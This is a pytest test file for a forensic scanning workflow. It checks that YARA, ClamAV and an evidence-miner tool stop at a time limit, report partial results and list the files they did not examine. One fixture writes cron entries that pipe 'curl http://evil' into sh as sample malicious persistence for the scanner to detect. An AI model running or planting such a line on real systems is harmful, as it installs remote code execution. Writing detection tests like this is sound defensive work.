"""A scanner that runs out of time must hand in its findings before the workflow stops it."""

import json
import math
import time

import pytest


@pytest.fixture
def scanner(make_tool, disk, monkeypatch):
    """Returns run(name, expire_after): a tool whose time is up after that many files."""
    for name in ("a", "b", "c"):
        (disk / name).write_bytes(b"x")

    scanned = []

    def run(name, expire_after):
        tool, _ = make_tool(name)

        def scan_one(path):
            scanned.append(path)
            if len(scanned) == expire_after:
                tool.config.scan_deadline = 0
            return "Test.Virus" if name == "clamav" else []

        for step in ("_download_rules", "_compile_rules", "_download_definitions", "_start_clamd", "_stop_clamd"):
            if hasattr(tool, step):
                monkeypatch.setattr(tool, step, lambda *_: None)
        monkeypatch.setattr(tool, "_scan_file" if name == "clamav" else "_match_file", scan_one)
        if expire_after == 0:
            tool.config.scan_deadline = 0
        return tool.run()

    run.scanned = scanned
    return run


@pytest.mark.parametrize("name", ["yara", "clamav"])
def test_files_left_when_time_is_up_are_listed(name, scanner, aws):
    result = scanner(name, expire_after=1)
    assert (result.status, result.files_scanned, result.errors_count) == ("partial", 1, 2)
    assert len(result.findings) == (1 if name == "clamav" else 0)
    listed = json.loads(aws.uploads[f"cases/case-1/{name}/raw/not_scanned.json"])
    assert {entry["file"] for entry in listed} == {"/a", "/b", "/c"} - set(scanner.scanned)


@pytest.mark.parametrize("name", ["yara", "clamav"])
def test_running_out_of_time_while_listing_files_is_reported(name, scanner):
    result = scanner(name, expire_after=0)
    assert (result.status, result.files_scanned) == ("partial", 0)


def test_evidence_miner_keeps_its_findings_when_time_is_up(make_tool, disk, aws):
    (disk / "etc" / "cron.d").mkdir(parents=True)
    jobs = {f"/etc/cron.d/{name}" for name in ("a", "b", "c")}
    for job in jobs:
        (disk / job[1:]).write_text("* * * * * root curl http://evil | sh\n")
    (disk / "tmp" / ".hidden").mkdir(parents=True)
    tool, _ = make_tool("evidence-miner")
    read_file = tool.reader.read_file
    examined = []

    def read_until_time_is_up(path, *args):
        if path in jobs:
            examined.append(path)
            tool.config.scan_deadline = 0
        return read_file(path, *args)

    tool.reader.read_file = read_until_time_is_up
    result = tool.run()
    assert result.status == "partial"
    assert [f.file_path for f in result.findings] == examined
    assert [f.metadata["sha256_error"] for f in result.findings] == ["The time limit was reached"]
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    not_analyzed = {entry["path"] for entry in artifacts["not_analyzed"]}
    assert not_analyzed >= (jobs - set(examined)) | {"/tmp"}


@pytest.mark.parametrize(
    "step, trigger, left",
    [
        ("read_file", "/etc/passwd", ["/home/a", "/home/b"]),
        ("list_directory", "/etc/systemd/system", ["/etc/systemd/system/a.service", "/etc/systemd/system/b.service"]),
    ],
    ids=["homes", "services"],
)
def test_evidence_miner_follows_no_links_after_the_deadline(make_tool, disk, aws, monkeypatch, step, trigger, left):
    # A crafted link can take a second to follow, and there can be thousands of them
    (disk / "etc" / "systemd" / "system").mkdir(parents=True)
    (disk / "home").mkdir()
    (disk / "etc" / "passwd").write_text("a:x:1:1::/home/a:/bin/sh\nb:x:1:1::/home/b:/bin/sh\n")
    for name in ("a", "b"):
        (disk / "etc" / "systemd" / "system" / f"{name}.service").write_text("[Service]\n")
    tool, _ = make_tool("evidence-miner")
    real_step, follow = getattr(tool.reader, step), tool.reader._follow
    followed = []

    def expire(path, *args):
        result = real_step(path, *args)
        if path == trigger:
            tool.config.scan_deadline = 0
            followed.clear()
        return result

    monkeypatch.setattr(tool.reader, step, expire)
    monkeypatch.setattr(tool.reader, "_follow", lambda path, *args: followed.append(path) or follow(path, *args))
    assert tool.run().status == "partial"
    assert set(followed).isdisjoint(left)
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"] if e["path"] in left] == left


@pytest.mark.parametrize("limit, expected", [("600", 600), (None, math.inf)])
def test_the_deadline_comes_from_the_task_definition(limit, expected, container, monkeypatch):
    for name in ("CASE_ID", "SNAPSHOT_ID", "TOOL_NAME", "EVIDENCE_BUCKET"):
        monkeypatch.setenv(name, "x")
    monkeypatch.delenv("SCAN_TIME_LIMIT_SECONDS", raising=False)
    if limit:
        monkeypatch.setenv("SCAN_TIME_LIMIT_SECONDS", limit)
    remaining = container("yara").ToolConfig().scan_deadline - time.monotonic()
    assert remaining == pytest.approx(expected, abs=5)
